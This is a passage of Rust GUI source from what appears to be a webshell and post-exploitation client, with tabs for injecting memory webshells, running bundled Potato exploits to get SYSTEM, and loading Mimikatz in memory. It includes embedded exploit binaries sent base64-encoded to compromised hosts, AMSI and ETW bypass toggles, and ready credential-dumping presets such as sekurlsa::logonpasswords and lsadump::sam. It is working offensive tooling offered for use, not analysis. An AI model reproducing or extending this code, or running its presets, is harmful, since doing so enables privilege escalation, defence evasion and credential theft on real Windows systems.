                            args["virtualPath"] = Value::String(st.url_pattern.trim().to_string());
                        }
                        st.error = None;
                        st.last_meta = Some(format!("ghostwebshell.{method}"));
                        st.started_at = Some(Instant::now());
                        st.pending = Some(backend.invoke_module(
                            shell_id,
                            "ghostwebshell",
                            build_module_params(method, args),
                        ));
                    } else {
                        if do_inject {
                            args["type"] = Value::String("vpp".to_string());
                            args["urlPattern"] = Value::String(st.url_pattern.trim().to_string());
                            args["password"] = Value::String(st.password.trim().to_string());
                            if !st.secret_key.trim().is_empty() {
                                args["secretKey"] = Value::String(st.secret_key.trim().to_string());
                            }
                            args["headerName"] = Value::String(st.header_name.trim().to_string());
                        }
                        st.error = None;
                        st.last_meta = Some(format!("memshell.dotnet.{method}"));
                        st.started_at = Some(Instant::now());
                        st.pending = Some(backend.invoke_module(
                            shell_id,
                            "memshell",
                            build_module_params(method, args),
                        ));
                    }
                }
            } else if do_inject && st.mode == "profile" {
                let prof = st.c2_profile.trim().to_string();
                if prof.is_empty() {
                    st.error = Some("请选择流量模板(c2_profile)".to_string());
                } else {
                    let url = st.url_pattern.trim().to_string();
                    let filter = st.filter_name.trim().to_string();
                    st.error = None;
                    st.last_meta = Some(format!("memshell.injectProfile · {prof}"));
                    st.started_at = Some(Instant::now());
                    st.pending = Some(backend.memshell_inject_profile(shell_id, url, filter, prof));
                }
            } else {
                let (method, mut args) = if do_list {
                    ("list", json!({}))
                } else if do_remove {
                    ("remove", json!({}))
                } else {
                    ("inject", json!({}))
                };
                if do_inject {
                    args["urlPattern"] = Value::String(st.url_pattern.trim().to_string());
                    args["password"] = Value::String(st.password.trim().to_string());
                    if !st.secret_key.trim().is_empty() {
                        args["secretKey"] = Value::String(st.secret_key.trim().to_string());
                    }
                    args["headerName"] = Value::String(st.header_name.trim().to_string());
                }
                if (do_inject || do_remove) && !st.filter_name.trim().is_empty() {
                    args["filterName"] = Value::String(st.filter_name.trim().to_string());
                }
                st.error = None;
                st.last_meta = Some(format!("memshell.{method}"));
                st.started_at = Some(Instant::now());
                st.pending = Some(backend.invoke_module(
                    shell_id,
                    "memshell",
                    build_module_params(method, args),
                ));
            }
        }
    }
}

// ---------------------------------------------------------------------------
// 5. PotatoToolTab: .NET potato privilege escalation (bundled WsPotato.exe)
// ---------------------------------------------------------------------------

const POTATO_WRAPPER_BYTES: &[u8] =
    include_bytes!("../../../../../assets/payloads/postex/WsPotato.exe");
const MIMIKATZ64_BYTES: &[u8] =
    include_bytes!("../../../../../assets/payloads/postex/mimikatz-64.exe");
const WS_MIMIKATZ_BYTES: &[u8] =
    include_bytes!("../../../../../assets/payloads/postex/WsMimikatz.exe");
const PILLAGER_BYTES: &[u8] = include_bytes!("../../../../../assets/payloads/postex/Pillager.exe");
const HUNTER_BYTES: &[u8] = include_bytes!("../../../../../assets/payloads/postex/hunter.exe");
const SHARPWEB_BYTES: &[u8] = include_bytes!("../../../../../assets/payloads/postex/SharpWeb.dll");
const SHARPWEB_HOST_BYTES: &[u8] =
    include_bytes!("../../../../../assets/runtime/csharp/out/WsSharpWeb.exe");
const PRINTNOTIFY_POTATO_BYTES: &[u8] =
    include_bytes!("../../../../../assets/payloads/postex/PrintNotifyPotato.dll");
const SWEETPOTATO_BYTES: &[u8] =
    include_bytes!("../../../../../assets/payloads/postex/SweetPotato.dll");
const GODPOTATO_BYTES: &[u8] =
    include_bytes!("../../../../../assets/payloads/postex/GodPotato.dll");
const SIGMAPOTATO_BYTES: &[u8] =
    include_bytes!("../../../../../assets/payloads/postex/SigmaPotato.dll");
const DEADPOTATO_BYTES: &[u8] =
    include_bytes!("../../../../../assets/payloads/postex/DeadPotato.dll");
const EFS_POTATO_BYTES: &[u8] =
    include_bytes!("../../../../../assets/payloads/postex/SharpEfsPotato.dll");
const SPOOLER_RPRN_BYTES: &[u8] =
    include_bytes!("../../../../../assets/payloads/postex/GslnRprn.dll");
const USERADD_BYTES: &[u8] = include_bytes!("../../../../../assets/payloads/postex/useradd.exe");

const POTATO_TOOLS: &[(&str, &str)] = &[
    ("auto", "自动尝试 (按顺序)"),
    ("GodPotato", "GodPotato · RPCSS/DCOM"),
    ("DeadPotato", "DeadPotato · RPCSS"),
    ("SigmaPotato", "SigmaPotato · RPCSS"),
    ("SharpEfsPotato", "SharpEfsPotato · EFSRPC/Spooler"),
    ("PrintNotifyPotato", "PrintNotifyPotato · DCOM"),
    ("SweetPotato", "SweetPotato · DCOM/BITS"),
    ("BadPotato", "BadPotato · Spooler"),
    ("EfsPotato", "EfsPotato · EFSRPC"),
    ("McpManagementPotato", "McpManagementPotato · MCP 管理服务"),
];

struct PotatoState {
    mode: String,
    ctx_tool: String,
    ctx_active: bool,
    ctx_tool_active: String,
    ctx_principal: String,
    ctx_current_user: String,
    ctx_context_id: String,
    tool: String,
    command: String,
    read_wait_ms: u32,
    spawn_to: String,
    terminate: bool,
    bypass_amsi: bool,
    bypass_etw: bool,
    output: String,
    console: String,
    show_raw: bool,
    last_task_id: Option<String>,
    last_elapsed_ms: Option<u64>,
    last_meta: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
    pending_op: String,
}

impl Default for PotatoState {
    fn default() -> Self {
        Self {
            mode: "context".to_string(),
            ctx_tool: "auto".to_string(),
            ctx_active: false,
            ctx_tool_active: String::new(),
            ctx_principal: String::new(),
            ctx_current_user: String::new(),
            ctx_context_id: String::new(),
            tool: "auto".to_string(),
            command: "cmd /c whoami".to_string(),
            read_wait_ms: 15000,
            spawn_to: DEFAULT_SHELLCODE_SPAWN_FILE.to_string(),
            terminate: true,
            bypass_amsi: true,
            bypass_etw: false,
            output: String::new(),
            console: String::new(),
            show_raw: false,
            last_task_id: None,
            last_elapsed_ms: None,
            last_meta: None,
            error: None,
            started_at: None,
            pending: None,
            pending_op: String::new(),
        }
    }
}

const POTATO_CTX_TOOLS: &[(&str, &str)] = &[
    (
        "auto",
        "自动尝试 (PrintNotify → Spooler/PrintSpoofer → SweetPotato → GodPotato → SigmaPotato → DeadPotato → EFS)",
    ),
    ("printnotify", "PrintNotifyPotato · DCOM"),
    ("spooler", "Spooler/PrintSpoofer · MS-RPRN"),
    ("sweetpotato", "SweetPotato · DCOM/BITS"),
    ("godpotato", "GodPotato · RPCSS/DCOM"),
    ("sigmapotato", "SigmaPotato · RPCSS"),
    ("deadpotato", "DeadPotato · RPCSS"),
    ("efs", "SharpEfsPotato · EFSRPC/Spooler"),
];

fn potato_sync_context(st: &mut PotatoState, value: &Value) {
    let active = jbool(value, "active").unwrap_or(false);
    st.ctx_active = active;
    if active {
        st.ctx_tool_active = jstr(value, "tool").to_string();
        st.ctx_principal = jstr(value, "principal").to_string();
        st.ctx_current_user = jstr(value, "currentUser").to_string();
        st.ctx_context_id = jstr(value, "contextId").to_string();
    } else {
        st.ctx_tool_active.clear();
        st.ctx_principal.clear();
        st.ctx_current_user.clear();
        st.ctx_context_id.clear();
    }
}

pub fn render_potato(ui: &mut Ui, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::PotatoTool);

    let mut do_cmd = false;
    let mut do_prepare = false;
    let mut do_release = false;
    let mut do_status = false;
    let mut do_verify = false;
    let mut do_cancel = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state
            .workbench_store
            .get_or_default::<PotatoState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            let op = st.pending_op.clone();
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    let kind = match op.as_str() {
                        "prepare" | "release" | "status" => "tokenmanager",
                        "verify" => "cmdexec",
                        _ => "shellcode",
                    };
                    st.output = pretty_json(&v);
                    st.console = format_console_result(kind, &v);
                    st.show_raw = false;
                    match op.as_str() {
                        "prepare" => {
                            if jbool(&v, "success").unwrap_or(false) {
                                st.ctx_active = true;
                                st.ctx_tool_active = jstr(&v, "tool").to_string();
                                st.ctx_principal = jstr(&v, "principal").to_string();
                                st.ctx_current_user = jstr(&v, "currentUser").to_string();
                                st.ctx_context_id = jstr(&v, "contextId").to_string();
                            } else {
                                st.ctx_active = false;
                            }
                        }
                        "release" => {
                            if jbool(&v, "success").unwrap_or(false) {
                                potato_sync_context(st, &json!({"active": false}));
                            }
                        }
                        "status" => potato_sync_context(st, &v),
                        _ => {}
                    }
                }
                Err(e) => {
                    let prefix = match op.as_str() {
                        "prepare" | "release" | "status" => "提权上下文调用失败",
                        "verify" => "身份验证命令失败",
                        _ => "Potato 执行失败",
                    };
                    let msg = format!("{prefix}: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }
    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }
    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    let (loading_now, can_run_now, mode_now, ctx_active_now) = {
        let st = state
            .workbench_store
            .get_or_default::<PotatoState>(shell_id);
        (
            st.pending.is_some(),
            st.mode == "context" || !st.command.trim().is_empty(),
            st.mode.clone(),
            st.ctx_active,
        )
    };
    if !loading_now
        && can_run_now
        && ui.input_mut(|i| i.consume_key(Modifiers::COMMAND, Key::Enter))
    {
        if mode_now == "context" {
            if ctx_active_now {
                do_verify = true;
            } else {
                do_prepare = true;
            }
        } else {
            do_cmd = true;
        }
    }

    workbench_toolbar(ui, &palette, |ui| {
        let st = state
            .workbench_store
            .get_or_default::<PotatoState>(shell_id);
        let loading = st.pending.is_some();
        ui.horizontal(|ui| {
            ui.label(
                RichText::new("potato · 提权")
                    .monospace()
                    .size(metrics::FONT_SM)
                    .color(palette.text_primary),
            );
            if st.mode == "context" {
                if st.ctx_active {
                    let who = if !st.ctx_current_user.is_empty() {
                        st.ctx_current_user.as_str()
                    } else {
                        "SYSTEM"
                    };
                    status_badge(
                        ui,
                        &palette,
                        &format!("SYSTEM 上下文已启用 · {who}"),
                        BadgeTone::Success,
                    );
                } else {
                    status_badge(ui, &palette, "上下文未启用", BadgeTone::Neutral);
                }
            } else {
                status_badge(ui, &palette, &st.tool, BadgeTone::Info);
            }
            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                ui.spacing_mut().item_spacing = Vec2::new(6.0, 0.0);
                if loading {
                    if secondary_button(ui, &palette, "取消").clicked() {
                        do_cancel = true;
                    }
                    ui.spinner();
                } else if st.mode == "context" {
                    if st.ctx_active {
                        if secondary_button(ui, &palette, "释放上下文")
                            .on_hover_text("释放 SYSTEM 令牌，后续模块恢复原进程令牌")
                            .clicked()
                        {
                            do_release = true;
                        }
                        if secondary_button(ui, &palette, "验证身份 (whoami)")
                            .on_hover_text("通过 cmdexec 执行 whoami 验证全局 SYSTEM 上下文")
                            .clicked()
                        {
                            do_verify = true;
                        }
                        if secondary_button(ui, &palette, "刷新状态").clicked() {
                            do_status = true;
                        }
                    } else {
                        if primary_button(ui, &palette, "提权并接管 (Prepare)")
                            .on_hover_text("进程内提权并缓存 SYSTEM 上下文 (Ctrl+Enter)")
                            .clicked()
                        {
                            do_prepare = true;
                        }
                        if secondary_button(ui, &palette, "刷新状态").clicked() {
                            do_status = true;
                        }
                    }
                } else {
                    let can_run = !st.command.trim().is_empty();
                    let resp = ui
                        .add_enabled_ui(can_run, |ui| primary_button(ui, &palette, "执行 (Run)"))
                        .inner
                        .on_hover_text("以 SYSTEM 执行单次命令 (Ctrl+Enter)")
                        .on_disabled_hover_text("请填写要执行的命令");
                    if resp.clicked() {
                        do_cmd = true;
                    }
                }
            });
        });
    });

    if do_cancel {
        let st = state
            .workbench_store
            .get_or_default::<PotatoState>(shell_id);
        st.pending = None;
        st.started_at = None;
        state.toast_info("已取消等待当前 Potato 请求");
    }

    ui.spacing_mut().item_spacing = Vec2::ZERO;
    {
        let st = state
            .workbench_store
            .get_or_default::<PotatoState>(shell_id);
        plugin_form_strip(ui, &palette, |ui| {
            ui.horizontal_wrapped(|ui| {
                form_label(ui, &palette, "执行方式:");
                if ghost_button(
                    ui,
                    &palette,
                    "全局 SYSTEM 上下文 (进程内)",
                    st.mode == "context",
                )
                .clicked()
                {
                    st.mode = "context".to_string();
                }
                if ghost_button(ui, &palette, "单次命令 (WsPotato.exe)", st.mode == "cmd").clicked()
                {
                    st.mode = "cmd".to_string();
                }
            });
            if st.mode == "context" {
                ui.horizontal_wrapped(|ui| {
                    form_label(ui, &palette, "提权工具:");
                    let cur = POTATO_CTX_TOOLS
                        .iter()
                        .find(|(id, _)| *id == st.ctx_tool)
                        .map(|(_, label)| *label)
                        .unwrap_or(st.ctx_tool.as_str());
                    egui::ComboBox::from_id_salt(("potato_ctx_tool", shell_id))
                        .selected_text(cur)
                        .width(260.0)
                        .show_ui(ui, |ui| {
                            for (id, label) in POTATO_CTX_TOOLS {
                                ui.selectable_value(&mut st.ctx_tool, (*id).to_string(), *label);
                            }
                        });
                    if st.ctx_active {
                        status_badge(ui, &palette, "SYSTEM 上下文已启用", BadgeTone::Success);
                    } else {
                        status_badge(ui, &palette, "未启用", BadgeTone::Neutral);
                    }
                });
                if st.ctx_active {
                    ui.horizontal_wrapped(|ui| {
                        form_label(ui, &palette, "当前身份:");
                        let who = if !st.ctx_current_user.is_empty() {
                            st.ctx_current_user.as_str()
                        } else {
                            st.ctx_principal.as_str()
                        };
                        status_badge(ui, &palette, who, BadgeTone::Success);
                        form_label(ui, &palette, "来源:");
                        status_badge(
                            ui,
                            &palette,
                            if st.ctx_tool_active.is_empty() {
                                "tokenmanager"
                            } else {
                                st.ctx_tool_active.as_str()
                            },
                            BadgeTone::Info,
                        );
                        if !st.ctx_context_id.is_empty() {
                            ui.label(
                                RichText::new(&st.ctx_context_id)
                                    .monospace()
                                    .size(metrics::FONT_XS)
                                    .color(palette.text_muted),
                            );
                        }
                    });
                }
                ui.label(
                    RichText::new(
                        "说明: 在目标进程内直接触发 DCOM/EFSR 提权并缓存 SYSTEM 令牌；启用后本会话后续模块调用自动在 SYSTEM 令牌下执行（文件读写按 SYSTEM 权限，命令执行与 Shellcode/Mimikatz 宿主进程以 SYSTEM 创建并跳过重复提权），可随时释放。要求当前进程令牌具备 SeImpersonatePrivilege（IIS AppPool / 服务账户常见；普通用户权限会直接报错，不再逐个土豆超时）。",
                    )
                    .size(metrics::FONT_XS)
                    .color(palette.text_muted),
                );
            } else {
                ui.horizontal_wrapped(|ui| {
                    form_label(ui, &palette, "提权方式:");
                    let current_label = POTATO_TOOLS
                        .iter()
                        .find(|(id, _)| *id == st.tool)
                        .map(|(_, label)| *label)
                        .unwrap_or(st.tool.as_str());
                    egui::ComboBox::from_id_salt(("potato_tool", shell_id))
                        .selected_text(current_label)
                        .width(220.0)
                        .show_ui(ui, |ui| {
                            for (id, label) in POTATO_TOOLS {
                                ui.selectable_value(&mut st.tool, (*id).to_string(), *label);
                            }
                        });
                    form_label(ui, &palette, "命令:");
                    form_input(
                        ui,
                        &mut st.command,
                        330.0,
                        "以 SYSTEM 执行的命令行，如 cmd /c whoami",
                    );
                    form_label(ui, &palette, "等待(ms):");
                    ui.add(
                        egui::DragValue::new(&mut st.read_wait_ms)
                            .range(1000..=MAX_SHELLCODE_WAIT_MS)
                            .suffix(" ms"),
                    );
                });
                ui.horizontal_wrapped(|ui| {
                    form_label(ui, &palette, "宿主进程:");
                    form_input(ui, &mut st.spawn_to, 300.0, DEFAULT_SHELLCODE_SPAWN_FILE);
                    ui.checkbox(&mut st.terminate, "执行后终止宿主");
                    ui.checkbox(&mut st.bypass_amsi, "bypassAmsi");
                    ui.checkbox(&mut st.bypass_etw, "bypassEtw");
                });
                ui.label(
                    RichText::new(
                        "说明: 通过内置 .NET Potato 工具（自动顺序 PrintNotify → SweetPotato → GodPotato → SigmaPotato → DeadPotato → SharpEfsPotato → BadPotato → EfsPotato）以 SYSTEM 执行单次命令并回显；若“全局 SYSTEM 上下文”已启用则宿主进程本身已是 SYSTEM，直接执行命令；“全局 SYSTEM 上下文”模式可一次提权长期复用。",
                    )
                    .size(metrics::FONT_XS)
                    .color(palette.text_muted),
                );
            }
        });
    }

    Frame::NONE
        .inner_margin(Margin::symmetric(10, 8))
        .show(ui, |ui| {
            let console_h = ui.available_height().max(240.0);
            let (loading, tid, elapsed, meta, mut console, mut raw, mut show_raw, mut err) = {
                let st = state
                    .workbench_store
                    .get_or_default::<PotatoState>(shell_id);
                (
                    st.pending.is_some(),
                    st.last_task_id.clone(),
                    st.last_elapsed_ms,
                    st.last_meta.clone(),
                    std::mem::take(&mut st.console),
                    std::mem::take(&mut st.output),
                    st.show_raw,
                    st.error.take(),
                )
            };
            render_console_pane(
                ui,
                &palette,
                state,
                &format!("potato_out_{shell_id}"),
                loading,
                tid.as_deref(),
                elapsed,
                meta.as_deref(),
                console_h,
                &mut console,
                &mut raw,
                &mut show_raw,
                &mut err,
            );
            let st = state
                .workbench_store
                .get_or_default::<PotatoState>(shell_id);
            st.console = console;
            st.output = raw;
            st.show_raw = show_raw;
            st.error = err;
        });

    if do_prepare {
        let st = state
            .workbench_store
            .get_or_default::<PotatoState>(shell_id);
        if st.pending.is_none() {
            let tool = st.ctx_tool.clone();
            let b64 = |bytes: &[u8]| {
                Value::String(base64::engine::general_purpose::STANDARD.encode(bytes))
            };
            let all = matches!(tool.as_str(), "auto" | "printnotify" | "dcompotato");
            let mut args_map = serde_json::Map::new();
            args_map.insert("tool".into(), Value::String(tool.clone()));
            if all || tool == "printnotify" {
                args_map.insert("printnotifyBase64".into(), b64(PRINTNOTIFY_POTATO_BYTES));
            }
            if all || tool == "spooler" || tool == "printspoofer" || tool == "gsln" {
                args_map.insert("spoolerBase64".into(), b64(SPOOLER_RPRN_BYTES));
            }
            if all || tool == "sweetpotato" {
                args_map.insert("sweetpotatoBase64".into(), b64(SWEETPOTATO_BYTES));
            }
            if all || tool == "godpotato" {
                args_map.insert("godpotatoBase64".into(), b64(GODPOTATO_BYTES));
            }
            if all || tool == "sigmapotato" || tool == "sigma" {
                args_map.insert("sigmapotatoBase64".into(), b64(SIGMAPOTATO_BYTES));
            }
            if all || tool == "deadpotato" || tool == "dead" {
                args_map.insert("deadpotatoBase64".into(), b64(DEADPOTATO_BYTES));
            }
            if all || tool == "efs" || tool == "coercedpotato" || tool == "coerced" {
                args_map.insert("efsBase64".into(), b64(EFS_POTATO_BYTES));
            }
            st.error = None;
            st.pending_op = "prepare".to_string();
            st.last_meta = Some(format!("tokenmanager · prepare ({tool})"));
            st.started_at = Some(Instant::now());
            st.pending = Some(backend.invoke_module(
                shell_id,
                "tokenmanager",
                build_module_params("prepare", Value::Object(args_map)),
            ));
        }
        return;
    }
    if do_release {
        let st = state
            .workbench_store
            .get_or_default::<PotatoState>(shell_id);
        if st.pending.is_none() {
            st.error = None;
            st.pending_op = "release".to_string();
            st.last_meta = Some("tokenmanager · release".to_string());
            st.started_at = Some(Instant::now());
            st.pending = Some(backend.invoke_module(
                shell_id,
                "tokenmanager",
                build_module_params("release", json!({})),
            ));
        }
        return;
    }
    if do_status {
        let st = state
            .workbench_store
            .get_or_default::<PotatoState>(shell_id);
        if st.pending.is_none() {
            st.error = None;
            st.pending_op = "status".to_string();
            st.last_meta = Some("tokenmanager · status".to_string());
            st.started_at = Some(Instant::now());
            st.pending = Some(backend.invoke_module(
                shell_id,
                "tokenmanager",
                build_module_params("status", json!({})),
            ));
        }
        return;
    }
    if do_verify {
        let st = state
            .workbench_store
            .get_or_default::<PotatoState>(shell_id);
        if st.pending.is_none() {
            st.error = None;
            st.pending_op = "verify".to_string();
            st.last_meta = Some("whoami (SYSTEM 上下文验证)".to_string());
            st.started_at = Some(Instant::now());
            st.pending = Some(backend.invoke_module(
                shell_id,
                "cmdexec",
                build_module_params("exec", json!({ "cmd": "whoami", "program": "" })),
            ));
        }
        return;
    }
    if do_cmd {
        let st = state
            .workbench_store
            .get_or_default::<PotatoState>(shell_id);
        if st.pending.is_none() {
            let cmd = st.command.trim().to_string();
            if cmd.is_empty() {
                st.error = Some("请填写要执行的命令".to_string());
            } else {
                let tool = st.tool.trim().to_string();
                let b64_cmd = base64::engine::general_purpose::STANDARD.encode(cmd.as_bytes());
                let command_line = format!("{tool} {b64_cmd}");
                let args = json!({
                    "assemblyBase64": base64::engine::general_purpose::STANDARD
                        .encode(POTATO_WRAPPER_BYTES),
                    "commandLine": command_line,
                    "is64": true,
                    "bypassAmsi": st.bypass_amsi,
                    "bypassEtw": st.bypass_etw,
                    "type": "spawn",
                    "excuteFile": st.spawn_to.trim(),
                    "readWaitTime": st.read_wait_ms.min(MAX_SHELLCODE_WAIT_MS),
                    "terminate": st.terminate,
                });
                st.error = None;
                st.pending_op = "cmd".to_string();
                st.last_meta = Some(format!("potato · {tool}"));
                st.started_at = Some(Instant::now());
                st.pending = Some(backend.invoke_module(
                    shell_id,
                    "shellcode",
                    build_module_params("run", args),
                ));
            }
        }
    }
}

// ---------------------------------------------------------------------------
// 6. MimikatzTab: in-memory mimikatz PE (bundled mimikatz-64.exe)
// ---------------------------------------------------------------------------

const MIMIKATZ_ARGS_PRESETS: &[(&str, &str)] = &[
    (
        "logonpasswords",
        "\"privilege::debug\" \"sekurlsa::logonpasswords\" \"exit\"",
    ),
    (
        "wdigest",
        "\"privilege::debug\" \"sekurlsa::wdigest\" \"exit\"",
    ),
    ("msv", "\"privilege::debug\" \"sekurlsa::msv\" \"exit\""),
    (
        "tickets",
        "\"privilege::debug\" \"sekurlsa::tickets\" \"exit\"",
    ),
    ("sam", "\"privilege::debug\" \"lsadump::sam\" \"exit\""),
    (
        "secrets",
        "\"privilege::debug\" \"lsadump::secrets\" \"exit\"",
    ),
    (
        "lsa /patch",
        "\"privilege::debug\" \"lsadump::lsa /patch\" \"exit\"",
    ),
];

struct MimikatzState {
    mode: String,
    args: String,
    read_wait_ms: u32,
    spawn_to: String,
    terminate: bool,
    output: String,
    console: String,
    show_raw: bool,
    last_task_id: Option<String>,
    last_elapsed_ms: Option<u64>,
    last_meta: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
}

impl Default for MimikatzState {
    fn default() -> Self {
        Self {
            mode: "inproc".to_string(),
            args: "\"privilege::debug\" \"sekurlsa::logonpasswords\" \"exit\"".to_string(),
            read_wait_ms: 30000,
            spawn_to: DEFAULT_SHELLCODE_SPAWN_FILE.to_string(),
            terminate: true,
            output: String::new(),
            console: String::new(),
            show_raw: false,
            last_task_id: None,
            last_elapsed_ms: None,
            last_meta: None,
            error: None,
            started_at: None,
            pending: None,
        }
    }
}

pub fn render_mimikatz(ui: &mut Ui, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::Mimikatz);

    let mut run_now = false;
    let mut do_cancel = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state
            .workbench_store
            .get_or_default::<MimikatzState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    st.output = pretty_json(&v);
                    st.console = format_console_result("mimikatz", &v);
                    st.show_raw = false;
                }
                Err(e) => {
                    let msg = format!("Mimikatz 执行失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }
    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }
    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    let (loading_now, can_run_now) = {
        let st = state
            .workbench_store
            .get_or_default::<MimikatzState>(shell_id);
        (st.pending.is_some(), !st.args.trim().is_empty())
    };
    if !loading_now
        && can_run_now
        && ui.input_mut(|i| i.consume_key(Modifiers::COMMAND, Key::Enter))
    {
        run_now = true;
    }

    let ctx_active = state
        .workbench_store
        .get::<PotatoState>(shell_id)
        .map(|p| p.ctx_active)
        .unwrap_or(false);

    workbench_toolbar(ui, &palette, |ui| {
        let st = state
            .workbench_store
            .get_or_default::<MimikatzState>(shell_id);
        let loading = st.pending.is_some();
        let can_run = !st.args.trim().is_empty();
        ui.horizontal(|ui| {
            ui.label(
                RichText::new("mimikatz · 内存凭据导出")
                    .monospace()
                    .size(metrics::FONT_SM)
                    .color(palette.text_primary),
            );
            status_badge(ui, &palette, "mimikatz-64", BadgeTone::Info);
            if ctx_active && st.mode == "inproc" {
                status_badge(
                    ui,
                    &palette,
                    "全局 SYSTEM 上下文已启用 · 跳过 Potato",
                    BadgeTone::Success,
                );
            }
            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                let resp = ui
                    .add_enabled_ui(can_run && !loading, |ui| {
                        primary_button(ui, &palette, "执行 (Run)")
                    })
                    .inner
                    .on_hover_text("内存加载 mimikatz 并执行 (Ctrl+Enter)")
                    .on_disabled_hover_text("请填写 mimikatz 参数");
                if resp.clicked() {
                    run_now = true;
                }
                if loading {
                    if secondary_button(ui, &palette, "取消").clicked() {
                        do_cancel = true;
                    }
                    ui.spinner();
                }
            });
        });
    });

    if do_cancel {
        let st = state
            .workbench_store
            .get_or_default::<MimikatzState>(shell_id);
        st.pending = None;
        st.started_at = None;
        state.toast_info("已取消等待当前 Mimikatz 请求");
    }

    ui.spacing_mut().item_spacing = Vec2::ZERO;
    {
        let st = state
            .workbench_store
            .get_or_default::<MimikatzState>(shell_id);
        plugin_form_strip(ui, &palette, |ui| {
            ui.horizontal_wrapped(|ui| {
                form_label(ui, &palette, "执行方式:");
                if ghost_button(
                    ui,
                    &palette,
                    "进程内提权 (Potato → SYSTEM → powerkatz)",
                    st.mode == "inproc",
                )
                .clicked()
                {
                    st.mode = "inproc".to_string();
                }
                if ghost_button(
                    ui,
                    &palette,
                    "直接加载 mimikatz-64.exe",
                    st.mode == "direct",
                )
                .clicked()
                {
                    st.mode = "direct".to_string();
                }
            });
            ui.horizontal_wrapped(|ui| {
                form_label(ui, &palette, "参数:");
                form_input(
                    ui,
                    &mut st.args,
                    520.0,
                    "\"privilege::debug\" \"sekurlsa::logonpasswords\" \"exit\"",
                );
                form_label(ui, &palette, "等待(ms):");
                ui.add(
                    egui::DragValue::new(&mut st.read_wait_ms)
                        .range(1000..=MAX_SHELLCODE_WAIT_MS)
                        .suffix(" ms"),
                );
            });
            ui.horizontal_wrapped(|ui| {
                form_label(ui, &palette, "快捷命令:");
                for (label, value) in MIMIKATZ_ARGS_PRESETS {
                    if ghost_button(ui, &palette, label, st.args.trim() == *value).clicked() {
                        st.args = (*value).to_string();
                    }
                }
            });
            if st.mode == "inproc" {
                ui.horizontal_wrapped(|ui| {
                    form_label(ui, &palette, "宿主进程:");
                    form_input(ui, &mut st.spawn_to, 300.0, DEFAULT_SHELLCODE_SPAWN_FILE);
                    ui.checkbox(&mut st.terminate, "执行后终止宿主");
                });
                ui.label(
                    RichText::new(
                        "说明 (进程内反射): 目标端后台线程执行：若“土豆提权”页已启用全局 SYSTEM 上下文，宿主进程直接以 SYSTEM 启动并跳过 Potato；否则依次用 PrintNotify/SweetPotato/GodPotato/EFSRPC 取 SYSTEM 令牌 → SetThreadToken → 反射映射 powerkatz.dll 执行 mimikatz，零 CreateProcess。需要目标进程具备 SeImpersonatePrivilege（IIS AppPool / 服务账户常见）；返回结果需要等待任务结束（较慢时把等待毫秒调到 40000~60000）。",
                    )
                    .size(metrics::FONT_XS)
                    .color(palette.text_muted),
                );
            } else {
                ui.horizontal_wrapped(|ui| {
                    form_label(ui, &palette, "宿主进程:");
                    form_input(ui, &mut st.spawn_to, 300.0, DEFAULT_SHELLCODE_SPAWN_FILE);
                    ui.checkbox(&mut st.terminate, "执行后终止宿主");
                });
                ui.label(
                    RichText::new(
                        "说明: 将内置 mimikatz-64.exe 转为内存 shellcode 注入宿主进程（默认 rundll32.exe）执行，参数附加在宿主进程命令行后；输出经管道回传。需要 Windows x64 目标与 SeDebugPrivilege（管理员/SYSTEM）；普通权限会话会回显 privilege::debug 失败。",
                    )
                    .size(metrics::FONT_XS)
                    .color(palette.text_muted),
                );
            }
        });
    }

    Frame::NONE
        .inner_margin(Margin::symmetric(10, 8))
        .show(ui, |ui| {
            let console_h = ui.available_height().max(240.0);
            let (loading, tid, elapsed, meta, mut console, mut raw, mut show_raw, mut err) = {
                let st = state
                    .workbench_store
                    .get_or_default::<MimikatzState>(shell_id);
                (
                    st.pending.is_some(),
                    st.last_task_id.clone(),
                    st.last_elapsed_ms,
                    st.last_meta.clone(),
                    std::mem::take(&mut st.console),
                    std::mem::take(&mut st.output),
                    st.show_raw,
                    st.error.take(),
                )
            };
            render_console_pane(
                ui,
                &palette,
                state,
                &format!("mimi_out_{shell_id}"),
                loading,
                tid.as_deref(),
                elapsed,
                meta.as_deref(),
                console_h,
                &mut console,
                &mut raw,
                &mut show_raw,
                &mut err,
            );
            let st = state
                .workbench_store
                .get_or_default::<MimikatzState>(shell_id);
            st.console = console;
            st.output = raw;
            st.show_raw = show_raw;
            st.error = err;
        });

    if run_now {
        let st = state
            .workbench_store
            .get_or_default::<MimikatzState>(shell_id);
        if st.pending.is_none() {
            let args_text = st.args.trim().to_string();
